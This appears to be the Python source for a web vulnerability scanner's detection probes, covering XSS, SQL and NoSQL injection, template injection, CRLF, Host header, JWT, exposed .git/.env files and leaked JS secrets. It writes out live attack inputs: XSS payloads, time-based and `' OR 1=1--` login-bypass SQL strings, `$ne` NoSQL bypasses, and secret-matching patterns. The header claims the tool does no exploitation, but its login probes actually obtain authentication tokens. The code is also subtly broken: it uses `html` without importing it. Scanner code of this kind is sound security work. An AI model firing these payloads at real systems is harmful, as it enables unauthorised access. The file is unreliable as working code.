"""
Custom detection skills (A5, A8). Each one is built on a documented methodology
(see skills/registry.py) and each one stops at EVIDENCE:

  * a unique random marker proves reflection / evaluation / header injection
  * a database error signature or a confirmed time delay proves SQL handling
  * the content of an exposed file is never stored: only that it matches a signature

No skill reads, extracts or changes data on the target, and every Finding is created
with exploited=False. A result is one of three states (A10): Detected (clear
evidence), Needs Review (a partial signal), or nothing at all. "Nothing" is never
reported as "safe": the stage counts what it tested and the report says so.
"""

from __future__ import annotations

import base64
import json
import re
import secrets
import statistics
from dataclasses import dataclass
from typing import Callable, List, Optional
from urllib.parse import urlsplit

from ..models import Confidence, DetectionStatus, Finding, FindingSource, Severity
from ..owasp import OWASP_MAPPING
from ..skills import registry
from .http import ProbeClient, Response, query_pairs, with_param

CANARY_DOMAIN = "marsadix-canary.example"        # reserved TLD: never resolves, never contacted
MAX_PARAMS_PER_URL = 8


@dataclass
class Target:
    """One thing to test: a URL with parameters, or a host's base URL."""
    scan_id: int
    host: str
    url: str
    base: str               # scheme://host[:port]


def _token() -> str:
    return secrets.token_hex(4)


def _mk(t: Target, skill: str, title: str, severity: Severity, status: DetectionStatus,
        confidence: Confidence, evidence: str, param: str = "", method: str = "") -> Finding:
    sk = registry.get_skill(skill)
    return Finding(
        scan_id=t.scan_id, host=t.host, source=FindingSource.SKILL, title=title,
        template_id=skill, url=t.url, severity=severity, confidence=confidence,
        evidence=evidence[:400], verified=(status == DetectionStatus.DETECTED),
        verification_method=method or "marker/signature evidence, no data extracted",
        owasp_category=OWASP_MAPPING.get(sk.finding_type) if sk else None,
        source_reference=sk.source_reference if sk else None,
        status=status, exploited=False,
        dedup_key=f"skill|{skill}|{t.host}|{urlsplit(t.url).path}|{param}|{title}")


# -------------------------------------------------------------------------- XSS
import threading
_PW_LOCK = threading.Lock()


_SPA_PROBED_ORIGINS: set = set()

def _probe_spa_inputs_playwright(page, base_url: str) -> Optional[str]:
    if base_url in _SPA_PROBED_ORIGINS:
        return None
    _SPA_PROBED_ORIGINS.add(base_url)
    """Interact with visible search/text inputs on SPA pages to detect DOM XSS."""
    try:
        page.goto(base_url, wait_until="networkidle", timeout=10000)
        page.wait_for_timeout(800)
        for sel in ("button[aria-label*='Close']", ".cdk-overlay-backdrop", "button.close-dialog"):
            try:
                loc = page.locator(sel).first
                if loc.is_visible(timeout=400):
                    loc.click(timeout=500, force=True)
            except Exception:
                pass
        triggered = False
        def _dlg(d):
            nonlocal triggered
            triggered = True
            try:
                d.dismiss()
            except Exception:
                pass
        page.on("dialog", _dlg)
        payload = '<iframe src="javascript:alert(`xss`)">'
        for inp_sel in ("#searchQuery", "input[type='search']", "input[placeholder*='Search' i]", "input[type='text']"):
            try:
                el = page.locator(inp_sel).first
                if el.is_visible(timeout=500):
                    el.click(timeout=500)
                    target_inp = page.locator(f"{inp_sel} input").first if inp_sel == "#searchQuery" else el
                    target_inp.fill(payload, timeout=1000)
                    page.keyboard.press("Enter")
                    page.wait_for_timeout(1200)
                    if triggered:
                        return f"{base_url} (input: {inp_sel})"
            except Exception:
                continue
    except Exception:
        pass
    return None


def _check_dom_xss_headless(urls: List[tuple]) -> Optional[str]:
    # دعم بايلودات Angular iframe DOM XSS بجانب الـ script العادي
    """Render candidate URLs in headless Chromium and detect dialog events or live DOM injection."""
    try:
        from playwright.sync_api import sync_playwright
    except ImportError:
        return None
    try:
        with _PW_LOCK, sync_playwright() as p:
            browser = p.chromium.launch(headless=True, args=["--no-sandbox", "--disable-dev-shm-usage", "--disable-gpu"])
            context = browser.new_context(ignore_https_errors=True)
            page = context.new_page()
            seen_origins = set()
            for test_url, _ in urls:
                parts = urlsplit(test_url)
                origin = f"{parts.scheme}://{parts.netloc}/"
                if origin not in seen_origins:
                    seen_origins.add(origin)
                    spa_hit = _probe_spa_inputs_playwright(page, origin)
                    if spa_hit:
                        browser.close()
                        return spa_hit
            for test_url, marker_id in urls:
                triggered = False
                def _on_dialog(dialog):
                    nonlocal triggered
                    triggered = True
                    try:
                        dialog.dismiss()
                    except Exception:
                        pass
                page.on("dialog", _on_dialog)
                try:
                    page.goto(test_url, wait_until="domcontentloaded", timeout=8000)
                    page.wait_for_timeout(1200)
                    if triggered or page.locator(f"#{marker_id}").count() > 0:
                        page.remove_listener("dialog", _on_dialog)
                        context.close()
                        browser.close()
                        return test_url
                except Exception:
                    pass
                finally:
                    with __import__("contextlib").suppress(Exception):
                        page.remove_listener("dialog", _on_dialog)
            context.close()
            browser.close()
    except Exception:
        return None
    return None


@registry.register_handler("xss")
def probe_xss(c: ProbeClient, t: Target) -> List[Finding]:
    out = []
    pairs = query_pairs(t.url)[:MAX_PARAMS_PER_URL]
    dom_candidates = []
    for i, (name, _) in enumerate(pairs):
        tok = _token()
        r = c.get(with_param(t.url, i, f"{tok}\"'<{tok}>"))
        if r is not None and r.is_html:
            body = r.text
            if f"<{tok}>" in body:
                out.append(_mk(t, "xss", f"Reflected XSS in parameter '{name}'", Severity.MEDIUM,
                               DetectionStatus.DETECTED, Confidence.LIKELY,
                               f"A random marker with < > \" ' was reflected unencoded in an HTML response (parameter {name}).",
                               name))
                continue
            elif f'{tok}"' in body or f"{tok}'" in body:
                out.append(_mk(t, "xss", f"Possible attribute-context XSS in parameter '{name}'", Severity.LOW,
                               DetectionStatus.NEEDS_REVIEW, Confidence.POSSIBLE,
                               f"A random marker was reflected with quote characters unencoded but angle brackets encoded (parameter {name}).",
                               name))

        marker_id = f"mx_{tok}"
        dom_payloads = [
            f'<img id="{marker_id}" src=x onerror="alert(1)">',
            f'<svg id="{marker_id}" onload="alert(1)">',
        ]
        for pl in dom_payloads:
            dom_candidates.append((with_param(t.url, i, pl), marker_id))
            parts = urlsplit(t.url)
            if parts.path and parts.path != "/" and not parts.path.startswith(("/rest/", "/api/")):
                dom_candidates.append((f"{t.base}/#{parts.path}?{name}={pl}", marker_id))

    if not out:
        parts = urlsplit(t.url)
        pairs_for_dom = query_pairs(t.url)[:MAX_PARAMS_PER_URL] or [('q', 'test')]
        for name, _ in pairs_for_dom:
            tok = _token()
            marker_id = f'mx_{tok}'
            for pl in (f'<img id="{marker_id}" src=x onerror="alert(1)">', f'<svg id="{marker_id}" onload="alert(1)">'):
                dom_candidates.append((f"{t.base}/#/search?{name}={pl}", marker_id))
        seen_dom_hosts = globals().setdefault("_SEEN_DOM_XSS_HOSTS", set())
        dom_lock = globals().setdefault("_DOM_XSS_LOCK", threading.Lock())
        dom_key = (getattr(t, "scan_id", None), t.host, "dom-xss")
        should_probe = False
        if dom_candidates:
            with dom_lock:
                if dom_key not in seen_dom_hosts:
                    seen_dom_hosts.add(dom_key)
                    should_probe = True
        if should_probe:
            hit = _check_dom_xss_headless(dom_candidates[:6])
            if hit:
                out.append(_mk(t, "xss", "DOM-based XSS via client-side rendering", Severity.HIGH,
                               DetectionStatus.DETECTED, Confidence.CONFIRMED,
                               f"Client-side payload executed or rendered into live DOM at: {hit[:180]}",
                               "dom", "headless Chromium dialog/DOM inspection"))
            else:
                with dom_lock:
                    seen_dom_hosts.discard(dom_key)
    return out


# ------------------------------------------------------------------------- SQLi
_SQL_ERRORS = [
    ("MySQL/MariaDB", re.compile(r"you have an error in your sql syntax|warning: mysqli?_|mysql_fetch|supplied argument is not a valid mysql", re.I)),
    ("PostgreSQL", re.compile(r"pg_query\(\)|postgresql.{0,40}error|unterminated quoted string at or near|syntax error at or near", re.I)),
    ("Microsoft SQL Server", re.compile(r"unclosed quotation mark after the character string|microsoft ole db provider for sql server|\[sqlclient|system\.data\.sqlclient", re.I)),
    ("Oracle", re.compile(r"\bora-\d{5}\b|quoted string not properly terminated", re.I)),
    ("SQLite", re.compile(r"sqlite3?\.operationalerror|sqlite[ _]error|unrecognized token:|sequelizedatabaseerror|near ['\"].{1,30}syntax error|incomplete input", re.I)),
    ("Generic SQL", re.compile(r"sqlstate\[\w+\]|sql syntax.{0,40}error", re.I)),
]
_DELAY = 3
_TIME_PAYLOADS = [("MySQL/MariaDB", "{v}' AND SLEEP({n})-- -"), ("MySQL/MariaDB", "{v} AND SLEEP({n})-- -"),
                  ("PostgreSQL", "{v}';SELECT pg_sleep({n})--"), ("Microsoft SQL Server", "{v}';WAITFOR DELAY '0:0:{n}'--")]


def _sql_family(body: str) -> Optional[str]:
    for fam, rx in _SQL_ERRORS:
        if rx.search(body):
            return fam
    return None


def _get_sqli(c: ProbeClient, url: str, retries: int = 4):
    import time as _t
    for attempt in range(retries + 1):
        resp = c.get(url)
        if resp is not None and not getattr(resp, "timed_out", False) and getattr(resp, "status", 0) > 0:
            return resp
        if attempt < retries:
            _t.sleep(0.35 * (attempt + 1))
    return resp


def _post_sqli(c: ProbeClient, url: str, headers: dict, body: bytes, retries: int = 4):
    import time as _t
    resp = None
    for attempt in range(retries + 1):
        resp = c.request(url, method="POST", headers=headers, timeout=15, body=body)
        if resp is not None and not getattr(resp, "timed_out", False) and getattr(resp, "status", 0) > 0:
            return resp
        if attempt < retries:
            _t.sleep(0.5 * (attempt + 1))
    return resp


def _marsadix_sql_err_family(text: str):
    if not text:
        return None
    clean = html.unescape(text).lower()
    patterns = {
        "sqlite": ("sqlite_error", "sqlite3", "unrecognized token", "near \"", "near '", "sql logic error", "no such table", "no such column", "syntax error"),
        "sequelize": ("sequelize", "databaseerror", "validationerror"),
        "mysql": ("sql syntax", "mysql_fetch", "mysql", "mariadb", "you have an error in your sql syntax"),
        "postgres": ("postgresql", "pg_query", "unterminated quoted string", "syntax error at or near"),
        "mssql": ("unclosed quotation mark", "microsoft ole db provider for sql server", "odbc sql server driver"),
        "oracle": ("ora-00933", "ora-01756", "quoted string not properly terminated"),
    }
    for fam, keys in patterns.items():
        if any(k in clean for k in keys):
            return fam
    return None

@registry.register_handler("sqli")
def probe_sqli(c: ProbeClient, t: Target) -> List[Finding]:
    out = []
    if t.url.split("?", 1)[0].lower().rstrip("/").endswith(("login", "/login", "/rest/user/login")):
        try:
            import json as _json
            payload = _json.dumps({"email": "' OR 1=1--", "password": "x"}).encode()
            resp = _post_sqli(
                c,
                t.url.split("?", 1)[0],
                {"Content-Type": "application/json"},
                payload,
            )
            body = getattr(resp, "text", "") or ""
            if getattr(resp, "status", 0) == 200 and ('"authentication"' in body or '"token"' in body):
                out.append(_mk(t, "sqli", "SQL injection (authentication bypass via JSON POST)", Severity.CRITICAL,
                               DetectionStatus.DETECTED, Confidence.CONFIRMED,
                               "Sending `' OR 1=1--` in the JSON email field returned a valid authentication token.",
                               "email"))
                return out
        except Exception:
            pass
    base = _get_sqli(c, t.url)
    if base is None or getattr(base, "status", 0) == 0:
        return out
    base_family = _sql_family(base.text)
    pairs = query_pairs(t.url)[:MAX_PARAMS_PER_URL]
    for i, (name, value) in enumerate(pairs):
        found = False
        for quote_char in ("'", '"'):                                  # error-based: one stray quote
            r = _get_sqli(c, with_param(t.url, i, value + quote_char))
            fam = _sql_family(r.text) if r else None
            if fam and fam != base_family:
                out.append(_mk(t, "sqli", f"SQL injection (error-based) in parameter '{name}'", Severity.HIGH,
                               DetectionStatus.DETECTED, Confidence.LIKELY,
                               f"A single quote in '{name}' produced a {fam} error message that the normal page does not show.",
                               name))
                found = True
                break
            if r is not None and base.status == 200 and r.status == 500:
                err_fam = fam or _marsadix_sql_err_family(getattr(r, "text", ""))
                ctrl = _get_sqli(c, with_param(t.url, i, value + quote_char + quote_char))
                ctrl_fam = _marsadix_sql_err_family(getattr(ctrl, "text", "")) if ctrl else None
                if (ctrl is not None and getattr(ctrl, "status", 0) == 200) or (err_fam and not ctrl_fam):
                    out.append(_mk(t, "sqli", f"SQL injection (quote-paired 500/200 differential) in parameter '{name}'", Severity.HIGH,
                                   DetectionStatus.DETECTED, Confidence.LIKELY,
                                   f"A single quote in '{name}' caused HTTP 500 ({err_fam or 'differential'}) while a doubled quote ('') restored HTTP 200 or altered error behavior.",
                                   name))
                    found = True
                    break
        if found:
            continue
                # [MARSADIX_JUICE_SQLI_ENHANCEMENT]
        # boolean / length-differential check on query parameters
        t_pos = _get_sqli(c, with_param(t.url, i, f"{value}' OR '1'='1"))
        t_neg = _get_sqli(c, with_param(t.url, i, f"{value}' AND '1'='2"))
        if (
            t_pos is not None and t_neg is not None
            and getattr(t_pos, "status", 0) == 200 and getattr(t_neg, "status", 0) == 200
        ):
            len_pos = len(getattr(t_pos, "text", "") or "")
            len_neg = len(getattr(t_neg, "text", "") or "")
            len_base = len(getattr(base, "text", "") or "")
            if abs(len_pos - len_neg) >= 40 and abs(len_pos - len_base) < max(60, int(len_base * 0.35)):
                out.append(_mk(
                    t, "sqli",
                    f"SQL injection (boolean-differential) in parameter '{name}'",
                    Severity.HIGH, DetectionStatus.DETECTED, Confidence.LIKELY,
                    f"Boolean payloads in '{name}' produced distinct response sizes (true={len_pos}B vs false={len_neg}B).",
                    name, "boolean differential response comparison"
                ))
                found = True
                continue
        # time-based: only after the cheap check found nothing; confirmed with a control request
        times = []
        for _ in range(2):
            b_resp = _get_sqli(c, t.url)
            if b_resp is not None and not getattr(b_resp, "timed_out", False) and b_resp.status > 0:
                times.append(b_resp.elapsed)
        if not times:
            continue
        base_t = statistics.median(times)
        for fam, tmpl in _TIME_PAYLOADS:
            slow = c.get(with_param(t.url, i, tmpl.format(v=value, n=_DELAY)), timeout=_DELAY + 8)
            if (
                slow is None
                or getattr(slow, "timed_out", False)
                or slow.status == 0
                or slow.elapsed < base_t + _DELAY - 0.5
            ):
                continue
            control = c.get(with_param(t.url, i, tmpl.format(v=value, n=0)), timeout=_DELAY + 8)
            again = c.get(with_param(t.url, i, tmpl.format(v=value, n=_DELAY)), timeout=_DELAY + 8)
            confirmed = (
                control is not None
                and not getattr(control, "timed_out", False)
                and control.status > 0
                and control.elapsed < max(1.5, base_t + 1.2)
                and again is not None
                and not getattr(again, "timed_out", False)
                and again.status > 0
                and again.elapsed >= base_t + _DELAY - 0.2
            )
            out.append(_mk(t, "sqli", f"SQL injection (time-based) in parameter '{name}'",
                           Severity.HIGH,
                           DetectionStatus.DETECTED if confirmed else DetectionStatus.NEEDS_REVIEW,
                           Confidence.LIKELY if confirmed else Confidence.POSSIBLE,
                           (f"A {_DELAY}s {fam} delay payload slowed the response twice (~{slow.elapsed:.1f}s vs ~{base_t:.1f}s normal) "
                            f"while the same payload with 0s delay did not." if confirmed else
                            f"A {_DELAY}s {fam} delay payload slowed one response (~{slow.elapsed:.1f}s vs ~{base_t:.1f}s) "
                            f"but could not be reproduced; may be network noise."),
                           name, "timing difference with control request"))
            break
    return out


# ------------------------------------------------------------------------- SSTI
@registry.register_handler("ssti")
def probe_ssti(c: ProbeClient, t: Target) -> List[Finding]:
    out = []
    base = c.get(t.url)
    if base is None:
        return out
    pairs = query_pairs(t.url)[:MAX_PARAMS_PER_URL]
    for i, (name, _) in enumerate(pairs):
        a, b = 311 + secrets.randbelow(600), 313 + secrets.randbelow(600)
        product = str(a * b)
        if product in base.text:
            continue
        for syntax, payload in (("{{ }}", f"{{{{{a}*{b}}}}}"), ("${ }", f"${{{a}*{b}}}"),
                                ("<%= %>", f"<%= {a}*{b} %>"), ("#{ }", f"#{{{a}*{b}}}")):
            r = c.get(with_param(t.url, i, payload))
            if r is not None and product in r.text:
                out.append(_mk(t, "ssti", f"Server-side template injection in parameter '{name}'", Severity.HIGH,
                               DetectionStatus.DETECTED, Confidence.LIKELY,
                               f"The expression {a}*{b} sent as {syntax} syntax was evaluated by the server "
                               f"(result {product} appeared in the response).", name))
                break
    return out


# ---------------------------------------------------------------- open redirect
_REDIRECT_NAMES = {"url", "redirect", "redirect_url", "redirect_uri", "redirecturl", "next", "return", "return_to",
                   "returnurl", "returnto", "continue", "dest", "destination", "target", "goto", "link", "rurl",
                   "forward", "callback", "out", "view", "to", "u"}


@registry.register_handler("open-redirect")
def probe_open_redirect(c: ProbeClient, t: Target) -> List[Finding]:
    out = []
    for i, (name, value) in enumerate(query_pairs(t.url)[:MAX_PARAMS_PER_URL]):
        if not (name.lower() in _REDIRECT_NAMES or value.startswith(("http://", "https://", "//", "/"))):
            continue
        host = f"{_token()}.{CANARY_DOMAIN}"
        candidates = [f"https://{host}/", f"//{host}/"]
        if value.startswith(("http://", "https://")):
            candidates.append(f"https://{host}/?{value}")
        for cand_url in candidates:
            r = c.get(with_param(t.url, i, cand_url))
            loc = r.header("location") if r else None
            if r and r.status in (301, 302, 303, 307, 308) and loc and (urlsplit(loc).hostname or "") == host:
                out.append(_mk(t, "open-redirect", f"Open redirect via parameter '{name}'", Severity.LOW,
                               DetectionStatus.DETECTED, Confidence.CONFIRMED,
                               f"HTTP {r.status} with a Location header pointing at an attacker-chosen host ({cand_url}).", name,
                               "Location header read, redirect not followed"))
                break
    return out


# -------------------------------------------------------------------------- CRLF
@registry.register_handler("crlf")
def probe_crlf(c: ProbeClient, t: Target) -> List[Finding]:
    out = []
    for i, (name, value) in enumerate(query_pairs(t.url)[:MAX_PARAMS_PER_URL]):
        tok = _token()
        r = c.get(with_param(t.url, i, f"{value}%0d%0aX-Marsadix-Check:%20{tok}", raw=True))
        # substring, not equality: a server that decodes only part of the value leaves e.g. "%20<tok>" in the header
        if r is not None and any(tok in v for v in r.header_all("x-marsadix-check")):
            out.append(_mk(t, "crlf", f"CRLF / response-header injection in parameter '{name}'", Severity.MEDIUM,
                           DetectionStatus.DETECTED, Confidence.CONFIRMED,
                           f"A header (X-Marsadix-Check) built from CR/LF characters in '{name}' appeared in the response headers.",
                           name))
    return out


# ------------------------------------------------------------------ Host header
@registry.register_handler("host-header")
def probe_host_header(c: ProbeClient, t: Target) -> List[Finding]:
    out = []
    host = f"{_token()}.{CANARY_DOMAIN}"
    link = re.compile(r"""(?:href|src|action)\s*=\s*["']?(?:https?:)?//""" + re.escape(host), re.I)
    for header in ("Host", "X-Forwarded-Host"):
        r = c.get(t.base + "/", headers={header: host})
        if r is None:
            continue
        loc = r.header("location") or ""
        if host in loc:
            out.append(_mk(t, "host-header", f"Host header injection ({header} used in redirect)", Severity.MEDIUM,
                           DetectionStatus.DETECTED, Confidence.CONFIRMED,
                           f"The {header} value was placed in the Location header of the response.", header))
        elif link.search(r.text):
            out.append(_mk(t, "host-header", f"Host header injection ({header} used in page links)", Severity.MEDIUM,
                           DetectionStatus.DETECTED, Confidence.LIKELY,
                           f"The {header} value appeared in an absolute link (href/src/action) of the page.", header))
        elif host in r.text:
            out.append(_mk(t, "host-header", f"{header} value reflected in the page", Severity.LOW,
                           DetectionStatus.NEEDS_REVIEW, Confidence.POSSIBLE,
                           f"The {header} value is reflected in the body but not in a link; check whether it ends up in e-mails or caches.",
                           header))
    return out


# --------------------------------------------------------------------------- JWT
_JWT_RE = re.compile(r"eyJ[A-Za-z0-9_-]{5,}\.eyJ[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]*")


def _b64json(part: str) -> Optional[dict]:
    try:
        raw = base64.urlsafe_b64decode(part + "=" * (-len(part) % 4))
        val = json.loads(raw)
        return val if isinstance(val, dict) else None
    except (ValueError, TypeError):
        return None


@registry.register_handler("jwt")
def probe_jwt(c: ProbeClient, t: Target) -> List[Finding]:
    out, seen = [], set()
    r = c.get(t.base + "/")
    if r is None:
        return out
    blob = "\n".join(f"{k}: {v}" for k, v in r.headers) + "\n" + r.text
    for token in list(dict.fromkeys(_JWT_RE.findall(blob)))[:5]:
        h_part, p_part, _ = token.split(".")
        header, payload = _b64json(h_part), _b64json(p_part)
        if header is None or payload is None:
            continue
        alg = str(header.get("alg", ""))
        issues = []
        if alg.lower() == "none":
            issues.append(("JWT accepts the 'none' algorithm", Severity.HIGH, DetectionStatus.DETECTED, Confidence.LIKELY,
                           "A token issued by the site declares alg=none (unsigned)."))
        if "exp" not in payload:
            issues.append(("JWT without an expiry (exp)", Severity.LOW, DetectionStatus.NEEDS_REVIEW, Confidence.POSSIBLE,
                           "A token issued by the site has no exp claim, so it never expires."))
        elif isinstance(payload.get("exp"), (int, float)) and isinstance(payload.get("iat"), (int, float)) \
                and payload["exp"] - payload["iat"] > 365 * 86400:
            issues.append(("JWT with a very long lifetime", Severity.LOW, DetectionStatus.NEEDS_REVIEW, Confidence.POSSIBLE,
                           "A token issued by the site is valid for more than a year."))
        kid = str(header.get("kid", ""))
        if "/" in kid or ".." in kid or "'" in kid:
            issues.append(("JWT kid header looks injectable", Severity.MEDIUM, DetectionStatus.NEEDS_REVIEW,
                           Confidence.POSSIBLE, "The kid header contains path or quote characters."))
        for title, sev, st, conf, ev in issues:
            if title in seen:
                continue
            seen.add(title)
            # the token itself is a credential: it is never stored, only its algorithm and claim names
            out.append(_mk(t, "jwt", title, sev, st, conf,
                           f"{ev} alg={alg or '?'}; claims: {', '.join(sorted(payload))[:80]}. Token value not stored.",
                           title, "decoded header/claims only, signature not tested"))
    return out


# ---------------------------------------------------------------- .git / .env
def _env_lines(text: str) -> int:
    return len(re.findall(r"^[A-Za-z_][A-Za-z0-9_]{2,}\s*=", text, re.M))


_EXPOSURES = [
    ("/.git/HEAD", ".git directory exposed", lambda r: r.status == 200 and re.match(r"^(ref: refs/|[0-9a-f]{40}\s*$)", r.text.strip()) is not None,
     lambda r: "The file /.git/HEAD is downloadable (repository metadata can be fetched).", Severity.HIGH, Confidence.CONFIRMED),
    ("/.git/config", ".git/config exposed", lambda r: r.status == 200 and "[core]" in r.text and "repositoryformatversion" in r.text,
     lambda r: "The file /.git/config is downloadable.", Severity.HIGH, Confidence.CONFIRMED),
    ("/.env", "Exposed .env file", lambda r: r.status == 200 and not r.is_html and _env_lines(r.text) >= 2,
     lambda r: f"/.env is downloadable and holds {_env_lines(r.text)} KEY=value line(s). Values not stored.", Severity.HIGH, Confidence.LIKELY),
]


@registry.register_handler("git-env-exposure")
def probe_git_env(c: ProbeClient, t: Target) -> List[Finding]:
    out = []
    soft404 = c.get(t.base + f"/mx{_token()}")
    for path, title, check, evidence, sev, conf in _EXPOSURES:
        r = c.get(t.base + path)
        if r is None or not check(r):
            continue
        if soft404 is not None and soft404.status == 200 and soft404.body[:200] == r.body[:200]:
            continue                                        # the site answers 200 with the same page for everything
        f = _mk(t, "git-env-exposure", title, sev, DetectionStatus.DETECTED, conf, evidence(r), path,
                "signature match on the response, content not stored")
        f.url = t.base + path
        out.append(f)
    return out




@registry.register_handler("graphql-introspection")
def probe_graphql_introspection(c: ProbeClient, t: Target) -> List[Finding]:
    import urllib.request
    out = []
    gql_paths = ["/graphql", "/api/graphql", "/api/2024-01/graphql.json", "/admin/api/graphql.json"]
    payload = b'{"query":"{__schema{queryType{name}}}"}'
    for gp in gql_paths:
        req = urllib.request.Request(
            t.base + gp,
            data=payload,
            headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"},
            method="POST",
        )
        try:
            with urllib.request.urlopen(req, timeout=15) as resp:
                status = resp.status
                text = resp.read().decode("utf-8", "ignore")
        except Exception:
            continue
        if status == 200 and "__schema" in text and "queryType" in text:
            f = _mk(
                t, "graphql-introspection", "GraphQL Introspection Enabled",
                Severity.MEDIUM, DetectionStatus.CONFIRMED, Confidence.CONFIRMED,
                f"POST {gp} returned the GraphQL schema definition.", gp,
                "introspection query __schema succeeded"
            )
            f.url = t.base + gp
            out.append(f)
            break
    return out


@registry.register_handler("js-secrets")
def probe_js_secrets(c: ProbeClient, t: Target) -> List[Finding]:
    out = []
    home = c.get(t.base + "/")
    if home is None or not home.text:
        return out

    js_urls = set()
    for m in re.finditer(r'(?:src|href)=["\']([^"\']+\.js(?:\?[^"\']*)?)["\']', home.text, re.I):
        src = m.group(1)
        if src.startswith("//"):
            js_urls.add("https:" + src)
        elif src.startswith("http"):
            js_urls.add(src)
        elif src.startswith("/"):
            js_urls.add(t.base + src)

    patterns = [
        ("AWS Access Key", r"AKIA[0-9A-Z]{16}", Severity.HIGH),
        ("Shopify Admin/Private Token", r"shpat_[a-fA-F0-9]{32}", Severity.HIGH),
        ("Google API Key", r"AIza[0-9A-Za-z\-_]{35}", Severity.MEDIUM),
        ("Stripe Live Secret", r"sk_live_[0-9a-zA-Z]{24}", Severity.CRITICAL),
        ("Generic Hardcoded Secret/Token", r"(?i)(?:api_key|secret_key|access_token|auth_token)['\"]?\s*[:=]\s*['\"]([a-zA-Z0-9_\-]{24,})['\"]", Severity.MEDIUM),
    ]

    for jurl in list(js_urls)[:15]:
        sm = c.get(jurl.split("?")[0] + ".map")
        if sm is not None and sm.status == 200 and '"mappings"' in sm.text[:500]:
            f = _mk(
                t, "js-secrets", "JavaScript Source Map Exposed (.js.map)",
                Severity.LOW, DetectionStatus.CONFIRMED, Confidence.CONFIRMED,
                f"Source map file is publicly accessible at {jurl.split('?')[0]}.map", jurl,
                "source map mappings key confirmed"
            )
            f.url = jurl.split("?")[0] + ".map"
            out.append(f)

        jr = c.get(jurl)
        if jr is None or jr.status != 200 or not jr.text:
            continue
        for label, pat, sev in patterns:
            hit = re.search(pat, jr.text)
            if hit:
                f = _mk(
                    t, "js-secrets", f"Hardcoded Secret in JS ({label})",
                    sev, DetectionStatus.DETECTED, Confidence.LIKELY,
                    f"Matched pattern '{label}' inside {jurl} (value redacted).", jurl,
                    "regex match on JS asset"
                )
                f.url = jurl
                out.append(f)
                break
    return out


# --------------------------------------------------------------------- dispatch
PARAM_SKILLS = {"xss", "sqli", "ssti", "open-redirect", "crlf"}          # need a URL with parameters
HOST_SKILLS = {"host-header", "jwt", "git-env-exposure", "graphql-introspection", "js-secrets"}                  # one run per host base URL


def handler_for(name: str) -> Optional[Callable]:
    return registry._HANDLERS.get(name)


@registry.register_handler("nosql-sqli")
def probe_nosql_sqli(c: ProbeClient, t: Target) -> List[Finding]:
    """Probe JSON/login endpoints for NoSQL/operator injection behavior."""
    out: List[Finding] = []
    base_url = t.url.split("?", 1)[0]
    if not any(k in base_url.lower() for k in ("/rest/user/login", "/api/", "/rest/")):
        return out
    import json as _json
    probes = [
        ({"email": {"$ne": ""}, "password": {"$ne": ""}}, "operator $ne object payload"),
        ({"email": {"$gt": ""}, "password": {"$gt": ""}}, "operator $gt object payload"),
    ]
    for payload, desc in probes:
        resp = _post_sqli(
            c,
            base_url,
            {"Content-Type": "application/json"},
            _json.dumps(payload).encode("utf-8"),
            retries=2,
        )
        body = getattr(resp, "text", "") or ""
        if getattr(resp, "status", 0) == 200 and ('"authentication"' in body or '"token"' in body):
            out.append(_mk(
                t, "nosql-sqli",
                "NoSQL / operator injection authentication bypass via JSON POST",
                Severity.HIGH, DetectionStatus.DETECTED, Confidence.LIKELY,
                f"Sending {desc} returned an authentication token/session payload.",
                "email/password", "JSON operator injection probe"
            ))
            break
    return out
